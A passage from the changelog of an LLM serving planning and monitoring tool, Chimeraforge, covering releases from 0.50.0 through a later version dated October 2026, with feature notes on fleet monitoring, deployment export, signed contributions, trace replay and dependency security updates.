- Make the fleet-monitor final-deadline regression fixture deterministic by expiring the real shared budget after the sixth completed native metadata result. A removed-final-guard negative control fails with exit 0; production deadline behavior is unchanged. This repairs a demonstrated scheduling assumption in the old 60 ms fixture.

### Monitoring runtime reliability

- Measure fleet metrics-completion intervals with the native high-resolution monotonic performance counter, preserving the separate event-loop clocks for scheduling, observation budgets and cleanup. Valid short windows no longer collapse to zero on coarse Windows event-loop clocks.
- Own and join serving-metadata observation tasks with native `asyncio.wait`, preserving categorical timeout/error results while propagating accepted cancellation before exposing a completed result. Repeated caller cancellation cannot abandon child cleanup; this addresses the demonstrated Python 3.10 `wait_for` completion/cancellation race.

## [0.76.0] - 2026-10-24

### Passive declared-fleet monitoring

- Typed async `api.monitor_fleet` and `monitor-fleet` observe one explicit vLLM/SGLang endpoint per original saved replica, retaining caller-order complete/error/cancelled/unstarted slots, native histogram windows and independently bound metadata prefixes. All declared slots, required identities, native SLOs, budget state and cleanup must qualify before a fleet pass; no pooled percentiles or physical-independence/capacity claim is made.
- One cooperative observation deadline, request-attempt/accepted-body budget and bounded HTTP concurrency cover metrics and every native metadata/fallback route. Identity encoding and per-response bounds prevent compressed expansion or optional-metadata handling from concealing a contract violation. Owned async streams, clients and pools are closed and tasks joined under a separate shared cleanup allowance; cancellation and cleanup overruns retain non-pass facts.
- Replica-labelled Prometheus output has one HELP/TYPE per family and protects the original saved plan against path/file-identity output aliases before contact. The installed CPU consumer exercises native three-replica CLI/API, partial quotas, JSON and textfile output against closed local passive protocol fixtures; no inference, GPU or model download is performed.
- Preserve the existing endpoint-only multi-replica/engine-DP behavior. Correct its demonstrated loss of a known BEFORE saved-configuration contradiction when AFTER becomes unavailable; unknown-only configuration remains unverified rather than a mismatch.
- Unexpected endpoint observation failures retain contacted-slot error state and class-only contextual diagnostics, preserving partial evidence, known mismatch/breach priority and owned cleanup.

### Release qualification

- Released independently from PR #132. The original feature implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39902501863); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.75.0] - 2026-10-24

### Offline deployment drift verification

- Typed `deployment_verify.verify_deployment` and `deploy-verify` compare generated JSON Compose and renderer-required companion bytes with an independently supplied original saved plan, selected candidate and complete image/model/device/port intent. The existing renderer and all native fidelity gates remain authoritative; original multi-replica candidates are preserved.
- Object whitespace/key order are immaterial, scalar types are exact and arrays remain ordered. Pre-interpolation doubled dollars stay literal. Required Ollama Modelfile bytes are compared only at the expected fixed sibling; actual mount paths, environment files, arbitrary YAML and runtime/provider state are never followed.
- Complete bounded duplicate-free UTF-8/finite JSON admission precedes capped diagnostics. Native no-link regular-file reads, input identity/alias protection and held hashes retain byte boundaries. Value-redacted paths/categories and sanitized public exception tracebacks preserve private actual values and unknown keys.
- Outcomes are 0 match, 5 admitted config/required-companion drift, and 1 invalid intent, malformed/unsafe/unavailable or overlimit input; native CLI syntax errors remain 2. A match means current-renderer consistency, not authenticity, registry or running-weight truth, atomic cross-file snapshot, physical GPU identity or performance.

### Release qualification

- Released independently from PR #131. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39895105613); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.74.0] - 2026-10-24

### Homogeneous multi-replica Compose export

- `deploy.export_deployment` accepts `replica_gpu_devices` and `replica_host_ports`; repeat `deploy --replica-devices GROUP --replica-port PORT` for each original selected replica. Online Linux CUDA vLLM/SGLang fleets render as `inference-1` through `inference-N`, preserving the original model/revision, quantization, context, TP/PP and per-replica batch without fabricating a one-agent candidate.
- Every native replica needs an explicit disjoint ordered GPU group and distinct loopback host port. Cardinality, aliases, namespace mixing, incomplete layouts, unsupported formats/backends/modes and mixing singular/matrix options refuse before output. Native population is bounded by `MAX_REPLICAS=16`; the 64-GPU export admission limit applies per replica, while the exact grand total is N x TP x PP and may exceed 64.
- Default and explicit single-replica exports retain exact prior content and metadata. Native checkpoint/quant/KV/platform/offload/LoRA/recurrent-state fidelity gates remain enforced. Compose host ordinals are not copied into container CUDA visibility.
- The installed CPU consumer and actual Compose parser exercise a real native three-replica candidate. Homogeneity describes saved serving settings, not verified physical GPU models or independent capacity. No router, scaler, device/topology/weight verification or engine startup is supplied; native batch-mode fleets remain outside this export scope.

### Release qualification

- Released independently from PR #130. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39890220637); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.73.0] - 2026-10-24

### Explicit deployment devices and Compose host ports

- The direct `deploy.export_deployment` API accepts `gpu_devices` and `host_port`; the existing `deploy` CLI accepts repeatable `--gpu-device` and Compose-only `--host-port`. Ordered canonical decimal ordinals or full GPU UUIDs bind Linux NVIDIA Compose reservations and systemd application visibility to the saved one-replica TP x PP count.
- Selections refuse mixed namespaces, duplicate/case-alias UUIDs, abbreviated UUIDs/MIG, malformed IDs, unsupported formats and cardinality mismatches before output. UUID casing is canonicalized. A named 64-GPU-per-replica export admission bound prevents unbounded native output; it is not a planner or host capability claim.
- Compose retains loopback-only publishing and each engine's native container port, emits device IDs instead of count, and does not copy host ordinals into container CUDA visibility. Requested Compose list order does not verify CUDA rank mapping. Default supported exports remain byte-identical; native checkpoint, quantization, platform and fidelity refusals remain enforced.
- The installed CPU consumer exports a real native two-GPU saved candidate through CLI/API, and host parser tests validate ordered ordinal/UUID reservations and ports. These offline declarations do not probe device availability/topology, download weights or start inference. Changed core, CLI and consumer modules have a real-import mypy gate.

### Release qualification

- Released independently from PR #129. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39885816890); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.72.0] - 2026-10-24

### Hardware alternatives in frozen-model studies

- `PlanScenario.changes.hardware`, `api.study_plan` and the existing `study` CLI compare exact case-insensitive canonical GPU registry entries through the ordinary replay/search gates. The full raw GPU specification is rebound, effective memory is recalculated natively, and saved model geometry, platform and original coefficient/quality bytes remain held.
- One full held hardware registry is bound into the study policy receipt. Source/base and alternative raw/effective GPU facts remain distinct; live policy changes abort the study. Physical configuration identity detects same-name geometry changes while excluding price and source metadata. Timing retains native extrapolation and applicable model-quality evidence remains measured.
- Explicit hardware cases refuse source cloud-instance pricing and GPU overrides, including same-name selection. Ordinary cases remain supported. Native compatibility, VRAM and price gates retain infeasible and unknown-price outcomes; explicit hourly assumptions retain their no-cloud rule. No host probe, inference, hardware/weights authentication or measured performance claim is introduced.
- Extend the existing installed CPU consumer with real CLI/API alternatives over saved plans and absent-producer bundles; type-check the changed study core, CLI and consumer. Bounded bundle-member alias protection rejects hardlink output aliases without walking arbitrary directories.

### Release qualification

- Refresh locked CI/evaluation dependencies after four new advisory findings: filelock 4.2.4 on Python 3.11+ and unaffected 3.20.3 on Python 3.10, plus setuptools 84.2.1. Conditional `eval`/`dev` requirements enforce the filelock boundary for public installs; build/dev setuptools requires at least 84.1.0. Native resolver markers preserve Python 3.10-3.14 support without ignoring advisories or changing core application dependencies. Sources: [filelock affected range and fix](https://github.com/tox-dev/filelock/security/advisories/GHSA-v4x8-3wr5-3wq8), [Windows SQLite locks](https://github.com/advisories/GHSA-9vhv-jxww-xfm5), [Windows soft locks](https://github.com/advisories/GHSA-567q-5qvw-pf92), and [setuptools fix](https://github.com/pypa/setuptools/security/advisories/GHSA-xmj3-9gf7-h52w).
- Released independently from PR #128. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39882733594); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.71.0] - 2026-10-22

### Trusted signed native comparisons

- `api.gate_signed_contributions` and `contribute gate` verify signed v2 artifact identities and explicit receiver trust before comparing public native measurements under the existing regression policy. Every verification result remains represented; untrusted payloads never supply comparisons.
- Complete populations, public commitments, observed controls, metric bases and actual token lengths qualify comparisons. Re-signed/reordered semantic copies remain inconclusive. Signed payload validation refuses supported TTFT/prefill alias and explicit output-cap arithmetic contradictions.
- Held envelope occurrence limits, bounded explicit keys/policy, protected outputs and compact installed/CPU consumers preserve the existing unsigned workflow. Signatures and conditional gates do not authenticate measurement truth, physical execution, saved-plan bindings or deployment readiness.

### Release qualification

- Disable repacked CPU weight buffers only in the isolated acceptance daemon with the pinned runtime's supported `LLAMA_ARG_REPACK=0` control. This addresses Ollama 0.35.1 reporting AMX CPU buffers as GPU memory; all placement/eligibility assertions and runtime/model pins remain enforced.
- Released independently from PR #125. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39098375155); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.70.0] - 2026-10-22

### Private prediction evidence bundles

- `PredictionBundle`, create/verify/score APIs and `bundle prediction-create`, `prediction-verify`, `prediction-score` preserve the original plan, bound inputs, explicit policy and every ordered native receipt for offline handoff. Original byte hashes and sizes survive receiving and scoring; negative, duplicate, extra, unavailable and zero-received populations remain represented by the existing scorer.
- Closed fixed inventories and a 32 MiB total transport bound include both manifests and all declared member occurrences. Held validation and scoring reuse verified bytes without rereading removed source files. Held creation objects retain consumed source-path protection; receivers protect their bundle root/members and aliases without reconstructing producer paths.
- Exclusive destination creation writes the outer manifest last without replacing existing directories. Partial publication remains visible; uncertain or foreign substitutions prevent cleanup. Original benchmark/harness content is explicitly private, while public metadata contains logical roles and digests. No automatic upload, sanitization or measurement-authentication claim is introduced.

### Release qualification

- Released independently from PR #124. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39097081229); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.69.0] - 2026-10-22

### Observed finite load points

- `api.assess_trace_envelope` and `trace-envelope` assess declared uniform cadences from whole saved campaigns offline. Closed cases and policy bind request commitments, complete replica populations, applied client controls and explicit SLO targets.
- Every request and replica must pass for an observed point to qualify. Missing, failed and unstarted evidence remains visible; known breaches survive an inconclusive overall result. Missing higher cells may retain a lower passing point, while known cross-cell control, cache, actual token-length and active mean-timing-basis contradictions or duplicate native executions prevent ranking.
- Missing native clock origins and nonpositive actual prompt/output counts block cell eligibility even when native requests completed; descriptive SLO outcomes and known breaches remain visible.
- The highest observed passing nominal cadence is a named cell only. No interpolation, capacity estimate, execution authentication or calibration qualification is implied. Original supported observations and timings remain unchanged; separate bounded declarations and charged campaign occurrences preserve held-input receipts and output alias protection.

### Release qualification

- Released independently from PR #123. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39095625926); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.68.0] - 2026-10-22

### Plan-bound native traces

- Async `api.replay_plan_trace`, defensive `PlanTraceReplay` and `trace --from-plan` preserve a validated saved candidate or verified bundle beside an unchanged native trace. Original held plan/workload hashes and ordered descriptors remain separate from the typed child's truthful null raw-file hash.
- Every requested output cap must equal the selected saved decode length before contact. The selected backend, optional recorded served alias, explicit arrival schedule, concurrency and timeouts are retained. Only nonnull saved SLO inputs are used; explicit CLI backend/SLO overrides are refused.
- Output caps are applied by the adapter. Context, TP/PP, batching, replicas, modifier/cache settings and modeled rate are not injected or represented as applied. Independent before/after serving bindings preserve contradictions and missing phases; actual token lengths are checked separately from caps.
- Complete native execution without a known binding mismatch exits 0, incomplete execution or a known mismatch exits 1, and invalid input/output exits 2. Native completion and SLO results remain independently visible. Output protects every held private input and bundle member before CLI contact and on save.
- The receiver validates and retains one held native snapshot. Existing native readers require an explicitly selected child; the wrapper does not authenticate measurements, immutable weights, physical hardware, independent runs, deployment or planner calibration.
- The isolated CPU daemon excludes GPU discovery and emits bounded categorical startup/offload/buffer observations on success and failure, retaining unknown/truncated facts and all existing placement assertions. This diagnoses a pinned-runtime placement failure without treating an unconfirmed accounting explanation as fact.

### Release qualification

- Released independently from PR #122. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39095324882); the publishing workflow separately validates and attests the exact versioned distributions before publication.

## [0.67.0] - 2026-10-22

### Whole-campaign regression gates

- `api.gate_trace_campaigns` and `gate --kind trace-campaign` compare two frozen serial campaigns offline under an explicit `TraceGatePolicy`. The receiver validates bounded held bytes, the complete manifest/population, every native child binding and every failed or unstarted slot.
- Known metric breaches remain visible when incomplete, incompatible or copied evidence prevents a decision. Semantic duplicate detection spans both arms and all replicas; execution completion remains separate from SLO outcomes. No survivor averaging, retry replacement or independence claim is introduced.
- Recorded native replay intervals must fit the enclosing serial slots in their shared monotonic clock domain. Shared trace evidence canonicalization now treats signed zero as the same measurement, preventing a copied execution from acquiring a new identity through equivalent real-number spellings.
- Existing installed wheel/sdist consumers exercise synthetic decision oracles; the existing CPU consumer gates its already-produced native campaigns without another model or job.

### Release qualification

- Refresh the locked `aiohttp` and `certifi` distributions to patched versions after the current dependency audit identified vulnerabilities in the previously qualified lock. The audit remains enforced during source and release validation.
- Make cooperative-drain acceptance independent of a 20 ms native completion assumption. Optional Compose capability-probe timeouts retain the existing unavailable-tool behavior; required hosted parser acceptance and actual parser failures remain fatal.
- Released independently from PR #121. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/39093088697); the publishing workflow separately validates and attests the exact versioned distributions before publication.
- Registry readiness now observes the actual pinned native uv command through the supported MCP SDK transport. Only the exact pre-application root-version absence diagnostic, zero raw stdout and a complete argv-bound process cleanup receipt allow a fresh attempt under one shared deadline. A separate pip dry-run no longer qualifies uv readiness; application, cancellation and other resolver failures remain terminal.
- CPU replay assertions emit a bounded categorical observation first, preserving counts, binding states and missing/invalid numeric fields without endpoints, hardware/model names or provider exception text. This improves diagnosis of the observed release assertion failure without asserting its unconfirmed cause.
- New campaign receiver/gate and native bootstrap modules are included in hosted static analysis. Source, installed artifacts, real CPU execution and public publication remain separate evidence.

## [0.66.0] - 2026-10-17

### Frozen prediction scorecards

- Typed `PredictionScorePolicy` / `PredictionScorecard`, `score_predictions` and `score` compare frozen saved candidate decode predictions with validated native benchmark receipts offline, without replanning or loading replacement current coefficients. Portable bundles additionally verify held producing bytes.
- A required plan fingerprint, candidate population, expected receipt counts and inclusive relative error band govern coverage. Native samples, counts, aggregates and supported server decode arithmetic are recalculated; producer audit/binding claims cannot qualify a row.
- Eligible single-stream Ollama evidence must match full typed serving geometry/hardware, actual token lengths, stable controls and compatible cache evidence. Modeled TP/PP, LoRA and offload restrictions remain separate from unverified live modifier/weight attestation. CPU/client GPU labels, incomplete or partial facts stay ineligible.
- Every missing, extra, mismatched, unavailable and duplicate row is retained. Duplicate groups cannot manufacture scored populations with relabeled metadata or equivalent numeric spellings. A unique comparable breach remains exit 1 even when other rows are incomplete; incomplete evidence cannot yield a within-band result.
- Narrow scorecards omit raw options, provider diagnostics, endpoints and paths. Atomic output protects every consumed plan/bundle, policy and native receipt. Existing installed consumers use explicit synthetic outcome oracles; existing CPU acceptance checks ineligibility using its already-produced native receipt.

### Validation

- Released independently from PR #120. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/38308065689); the publishing workflow separately validates and attests the exact versioned distributions before publication. Scoring does not authenticate measurements, served hardware/weights, independent execution, preregistration or calibration and never automatically refits coefficients.

## [0.65.0] - 2026-10-17

### Signed contributions and private replay

- Optional Ed25519 signing authenticates the exact public payload bytes and signer key. Current PlanBenchmark populations, aggregates and supported native arithmetic are validated; private prompts/options become commitments, while completions, raw options, endpoint paths and provider messages are omitted.
- Explicit receiver keys establish trust separately from signature validity. Async private replay matches the original prompt and recorded adapter map before contact, retaining native populations, known contradictions, descriptive metrics and unavailable facts. Original wire defaults and realized Poisson schedules remain unverified.
- Current Ollama option injection and omitted/default tags are normalized in separate comparison views without rewriting original signed facts. Partial/unknown-basis evidence cannot yield favorable comparisons; inconsistent postcontact counters retain known components without fabricated not-started totals.
- CLI v1/v2 dispatch preserves unsigned workflows, emits bounded JSON errors, and protects consumed receipt/key/workload files and aliases before replay. Signed artifacts remain outside planner quarantine and aggregation. Shared runner diagnostics retain failure categories/counts without provider exception bodies.
- The direct optional `sign` extra uses cryptography 50.0.2-compatible interfaces and is included by `all`. Existing installed consumers qualify candidate artifacts separately from source mocks and native inference.

### Validation

- Released independently from PR #119. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/38304618141); the publishing workflow separately validates and attests the exact versioned distributions before publication. Signatures do not prove measurement truth, served weights, original hardware, independent execution or planner calibration.

## [0.64.0] - 2026-10-17

### Serial trace campaigns

- Async `replay_trace_campaign` / defensive `TraceCampaign` and `trace-campaign` freeze one held workload and its client-recorded manifest before endpoint contact. Serial replicas retain unmodified native receipts; the original file hash remains separate from truthful typed-child raw hashes.
- Declared 1–16 replicas and up to 4096 total requests stop after the first incomplete execution. Native failed/partial/cancelled populations remain intact; replay-boundary failures are categorical, and every successor stays declared not-started without fabricated measurements. SLO outcomes remain distinct from execution completion.
- A whole campaign budget covers admission, preflight, metadata and replay. Owned task/event races signal cooperative native stop and drain full receipts without cancelling away evidence. External task cancellation propagates after cleanup; simultaneous final completion and stop retain completed outcome plus the control observation.
- Shared adapter cleanup diagnostics log backend/stage and closed categories without private exception text or tracebacks, preserving original failure/cancellation precedence. Atomic campaign output protects original input and hardlink aliases.
- The existing pinned hosted CPU consumer adds two short serial replicas on its existing model and a no-inference missing-model campaign. No new model, server or hosted job is introduced; source mocks and future installed/native qualification remain separate.

### Validation

- Released independently from PR #118. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/38294066603); the publishing workflow separately validates and attests the exact versioned distributions before publication. External preregistration/time authentication, independent cold/cache runs, GPU geometry, served weights and physical provider termination remain unverified. Cooperative drain is not a guaranteed wall-time return; population bounds are not a serialization-byte ceiling.

## [0.63.0] - 2026-10-17

### Queue-inclusive trace regression gates

- Typed `TraceGatePolicy` / `gate_traces` and `gate --kind trace` compare every ordered saved trace population; benchmark gating remains the default. Goodput and full-population p95 latency, first output and per-request mean TPOT have explicit fractional rules and distinct timing bases.
- Strict bounded held receipts verify fingerprints and reconstruct native arithmetic, request timing, SLO states, execution counts and goodput. Valid incomplete, stopped, missing-origin or cleanup-failed executions remain retained inconclusive evidence.
- Matched schedules, caps, observed token lengths, before/after controls and request-position cache observations govern eligibility. Copied executions cannot manufacture replicates by changing labels, clock origins or request IDs. Zero metric baselines remain inconclusive.
- Atomic decisions protect every consumed receipt and policy, retain all paired and unpaired inputs and omit arbitrary provider payloads. Existing installed consumers exercise all four CLI outcomes with explicit synthetic protocol fixtures; the existing CPU trace slot checks copied-execution refusal without another model run.

### Validation

- Released independently from PR #117. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/38289257404); the publishing workflow separately validates and attests the exact versioned distributions before publication. no physical authentication, independent cold execution or GPU qualification is claimed.

## [0.62.0] - 2026-10-17

### Native streaming trace observations

- vLLM, SGLang and TGI expose `generate_observed` to the existing async `replay_trace` API and `trace` CLI, retaining visible first output, native counts and valid rate-unavailable completions.
- OpenAI adapters request delta token IDs and final usage; TGI includes final/control tokens. Complete native coverage must reconcile with final counts and respect the outgoing output cap. Mean decode timing uses native output arrivals, including EOS, without assigning different times to frames buffered in one transport packet.
- Bounded SSE parsing requires successful finish and final usage plus DONE for OpenAI, or final details plus normal EOF for TGI. In-band errors, malformed metadata, partial transport and exceeded output caps refuse completion. Cleanup and cancellation preserve the full trace population without private response bodies.
- Existing installed wheel/sdist consumers exercise all three adapters through the public trace CLI using explicitly synthetic HTTP protocol fixtures. Existing real hosted CPU inference remains separate; no native GPU engine or hardware qualification is claimed.
- Release readiness recognizes only complete exact-version absence proofs for the bare package or its requested MCP extra. Extra dependency, compatibility, HTTP or metadata clauses remain fatal; the single application probe and shared deadline are preserved.

### Validation

- Released independently from PR #116. The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/38280237153); the publishing workflow separately validates and attests the exact versioned distributions before publication. Synthetic streaming protocol checks do not establish GPU execution or physical serving performance.

## [0.61.0] - 2026-10-12

### Scope-aware measured regression gates

- `gate` and typed `gate_benchmarks` apply nonempty native metric rules to exactly declared ordered baseline/candidate populations; every pair is retained, so a favorable average cannot hide a failed pair.
- Strict bounded held receipt reads verify fingerprints, native sample counts and recalculated aggregates; complete workload/actual lengths, before/after observed controls and paired intentional treatments govern eligibility. Persisted planner audits and client GPU labels are not evidence.
- Complete output-token/client-wall rates remain distinct from Ollama server and SSE client decode/prefill/request timing bases. Default missing-cache refusal and an explicit absence-only opt-out preserve unknown scope and known drift; malformed, regression and inconclusive results have separate API/CLI outcomes.
- Defensive atomic receipts protect all consumed inputs/policies and retain byte identities without private options or arbitrary provider payloads. Existing installed wheel/sdist protocol acceptance and two actual hosted CPU benchmark executions are wired without shared-machine performance thresholds; The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/37959314609); release publication repeats qualification on the versioned artifacts.

### Validation
- Released independently from PR #115; the publishing workflow validates and attests the exact versioned distributions before publication.
- Public resolver failures retain bounded categorical hints and only package names already present in the canonical public-PyPI lock, without raw clauses, URLs, paths or response bodies. Retry and application-probe policy remains unchanged. The original v0.60.0 resolver cause is unconfirmed; its registry-only retry passed at the unchanged tag.

## [0.60.0] - 2026-10-12

### Real request-trace replay

- `trace workload.json` and async typed `replay_trace` execute bounded explicit prompt/output-cap/arrival workloads through the existing backend lifecycle, with a concurrency limit and scheduled-phase deadline.
- Complete population receipts retain failures, partial output, cancellation and not-started requests. High-resolution monotonic client timing separates scheduler lag, client queue, observed first output and queue-inclusive terminal latency; goodput uses the full workload horizon.
- Ollama streaming observes real first output while preserving native prefill and mean server-decode bases. Legacy adapters keep unsupported first-output timing unknown; missing required evidence cannot qualify a joint target. Requested caps and actual native token counts remain separate.
- Receipts bind canonical workload and original file SHA256 without prompts, completions or provider error bodies, reject output/input aliases, and preserve observed serving metadata and cleanup outcomes. Existing installed CPU acceptance runs varied real traces on the pinned endpoint without a machine-speed or GPU qualification gate; The introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/37955012604); release publication repeats qualification on the versioned artifacts.

### Validation
- Released independently from PR #114; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.59.0] - 2026-10-12

### Frozen-context workload and cost sensitivity

- `study PLAN_OR_BUNDLE --cases cases.json` and typed `PlanScenario`/`study_plan` APIs compare bounded explicit workload, context, SLO, budget, duty and cost assumptions through the ordinary planner.
- Every case consumes the same verified coefficients/quality and bound model/GPU/platform, with current engine-support, cloud, grid, unsigned quarantine and time observations captured once. Policy/registry changes abort rather than mix contexts.
- Reports retain infeasible cases and native gate reasons, recommendation/configuration changes, provenance and native-unit estimated deltas, with original versus current fact scope explicit. Operator hourly GPU cost is separate from physical geometry and cannot replace cloud instance pricing.
- Input/output collision guards preserve producer files; legacy unbound plans and unsupported changes refuse clearly. Existing installed wheel/sdist acceptance exercises actual CLI and Python studies without new models or jobs; the introduced implementation passed [hosted source acceptance](https://github.com/Sahil170595/Chimeraforge/actions/runs/37955013473); release publication repeats qualification on the versioned artifacts.

### Validation
- Released independently from PR #113; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.58.0] - 2026-10-12

### Portable saved-plan handoff

- `bundle create/verify/check` and typed Python APIs preserve original plan bytes/fingerprint/producer paths while carrying exactly bound corpus and quality files, including implicitly consumed measured corpora.
- Strict role membership, SHA256/byte sizes, bounded reads and input-semantic checks reject substituted, missing, extra, linked or malformed inputs. Creation validates dependencies before atomically publishing a staged directory.
- Offline shared-planner replay consumes held verified bytes after relocation and producer removal, exposes producer/local source receipts separately, and retains current tool/policy/hardware/price/cloud checks. Verification remains content integrity, not source authentication, served-weight proof or performance qualification.
- Legacy missing byte bindings and nonempty contribution file dependencies are actionable refusals. Sharing harness inputs may disclose private data. Existing installed wheel/sdist consumers now accept a Linux-produced handoff on every supported OS; Release publication repeats hosted qualification on the exact versioned artifacts.

### Validation
- Released independently from PR #112; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.57.0] - 2026-10-12

### Added
- Immutable Hugging Face checkpoint metadata through resolution, saved plans, deployment export and recheck. Online resolution establishes one commit before reading config; receipts bind consumed config bytes and declared weight metadata without downloading weights.
- `plan --revision REF` for one model, repeated `--revision MODEL=REF` for multiple models, and Python `PlanRequest.model_revisions` / `resolve_spec(hf_revision=...)`. Explicit revisions refuse unavailable offline targets rather than substitute another cache or registry approximation.
- vLLM, TGI and SGLang deployment/launch commands retain the resolved commit. Ollama cannot represent an HF revision and refuses that conversion.
- Offline checkpoint rechecks distinguish producing metadata, unknown current moving refs and unverified served weights; `check --network` explicitly refreshes Hub metadata and requested-ref state. Existing v1/v2 snapshots remain loadable without inventing missing identity.

### Validation
- Released independently from PR #111; the publishing workflow validates and attests the exact versioned distributions before publication.
- Registry readiness also requires the pinned uv resolver's supported dry-run with the MCP SDK child environment, under the existing deadline. Only an unavailable exact release is polled; other resolver failures stop publication. The same resolver path qualifies the built candidate before one MCP probe. Public file visibility alone did not qualify uv in the v0.56.1 first attempt; its registry-only retry passed at the unchanged tag, and the historical CDN cause remains unconfirmed.

## [0.56.1] - 2026-10-12

### Changed
- The CLI README documents the individually released saved-plan check/benchmark/monitor, Streamable HTTP MCP and contribution review/replay workflows.
- Deployment examples select a matching saved vLLM/FP16/single-replica candidate before using a versioned engine image and carry explicit SLOs into subsequent commands. No runtime implementation changes.

### Validation
- Released independently from PR #110; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.56.0] - 2026-10-12

### Added
- `contribute review` and `contribute replay` plus typed APIs produce fingerprinted receipts for explicit dispositions and bounded new executions of unsigned legacy contributions.
- Receipts preserve missing original bindings, actual counts, unknown timing and hardware/backend mismatches without changing quarantine or promoting unsigned declarations into trusted measurements.
- Registry publication waits for exact version filenames and SHA256 visibility in both PyPI JSON and the installer's Simple API before the public runtime probe. CPU acceptance logs only aggregate hardware states and before/after device/size/context fields, retaining strict mismatch and qualification assertions.

### Validation
- Released independently from PR #109; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.55.0] - 2026-10-12

### Added
- `mcp --transport streamable-http` exposes the native MCP transport on loopback with server-owned network policy, bounded sessions/body sizes and fixed synchronous-tool admission.
- Timeout or client cancellation does not release an occupied worker until its underlying work finishes. Protocol controls remain responsive and shutdown drains owned workers. Stdio remains available.
- Registry runtime arguments use the supported `--with` extra pinned to the advertised package version and omit the incompatible PyPI root index URL. The actual metadata-generated command is exercised against the built candidate before publishing and against public PyPI before registry publication.
- The real five-tool HTTP integration client now waits for the server's existing response deadline plus transport margin; production deadlines, admission limits and adversarial test budgets are unchanged.

### Validation
- Released independently from PR #108; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.54.0] - 2026-10-12

### Added
- Plan-bound `monitor` and typed `api.monitor_plan` carry saved TTFT/TPOT targets into bounded passive monitoring and bracket completed windows with serving metadata.
- Native SLO outcomes remain separate from model/backend binding; missing geometry, workload, replica topology or immutable weights stays unverified. Cancellation retains bounded cooperative adapter cleanup.

### Validation
- Released independently from PR #107; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.53.0] - 2026-10-12

### Added
- Plan-bound `bench` and typed `api.benchmark_plan` compare one saved candidate with observed serving configuration and native request measurements.
- Receipts retain actual prompt/output counts, cache observations, request failures and model/hardware/backend contradictions. Single-stream, fleet, queueing and immutable-weight claims remain distinct.

### Validation
- Released independently from PR #106; the publishing workflow validates and attests the exact versioned distributions before publication.

## [0.52.0] - 2026-10-12

### Added
- `check` and typed `api.check_plan` recheck saved deployment plans against current offline facts, retaining changed inputs, native gate reasons, candidate transitions and modeled deltas.
- Newly saved plans bind resolved model/hardware/platform facts, consumed corpus and quality bytes, cloud context and contribution membership for offline replay without reprobe or input mutation.
- Released schema-v1 plans retain partial checks with unavailable bindings explicit. Unchanged recommendations do not establish serving performance or immutable weights.

### Validation
- Released independently from PR #105. The exact versioned candidate is validated by the publishing workflow, including installed distributions, actual CPU serving and MCP container calls.

## [0.51.0] - 2026-10-08

### Added
- Validated public planning API and `plan --save` snapshots with effective inputs, resolved specifications, provenance and integrity checks.
- `deploy` exports faithful serving commands, Compose configurations, Ollama Modelfiles and native service units from a saved candidate, refusing configurations it cannot represent.
- `monitor` observes explicit latency SLOs from model-scoped Prometheus histogram windows, retaining breach and unknown decisions without claiming deployment qualification.
- Explicit installed backend plugins through a documented entry-point interface, with lazy discovery, lifecycle ownership and failure handling shared by benchmarking and safety evaluation.
- `serve` exposes bounded local planning over loopback HTTP, with strict request validation and Host/Origin/Referer protections.

### Fixed
- Deployment export normalizes accepted uppercase KV modes before fidelity checks and serving flags while preserving the saved plan and its fingerprint.
- Printed provisioning commands use the actual quoted output destination, including every Compose command and native Ollama companion files.

## [0.50.0] - 2026-10-04

### Added
- **`chimeraforge contribute export|verify|import|list` and `plan --contributions`: the first step toward a shared measured corpus.** This is the roadmap's Phase 9 federated corpus, built in the shape it says stays honest.
  - **Contribution files:** `export` turns `bench` results into one file each, holding the environment fingerprint (GPU and its memory, driver, CUDA, OS, engine and version, chimeraforge version), the per-run decode and TTFT figures, and a SHA-256 content id.
    - Refused: a result with no GPU name (it cannot be attributed to hardware), or fewer than 3 runs (the bundled corpus's own minimum).
    - A decode CV above 5% is flagged "unstable" and kept. Outliers are published, not dropped.
  - **Unsigned, and it says so:** the id proves the file is unaltered since export. It does not prove who ran the benchmark or that the numbers are real. `verify` checks schema and hash.
  - **Quarantine:** `import` verifies a file and adds it, deduplicated by id. Nothing in it ever reaches the bundled corpus or the `measure` corpus.
  - **Use only on request:** `plan --contributions` (and MCP `use_contributions`) reads the quarantine for an exact model, engine, quant and GPU match, taking the median of the matching contributions.
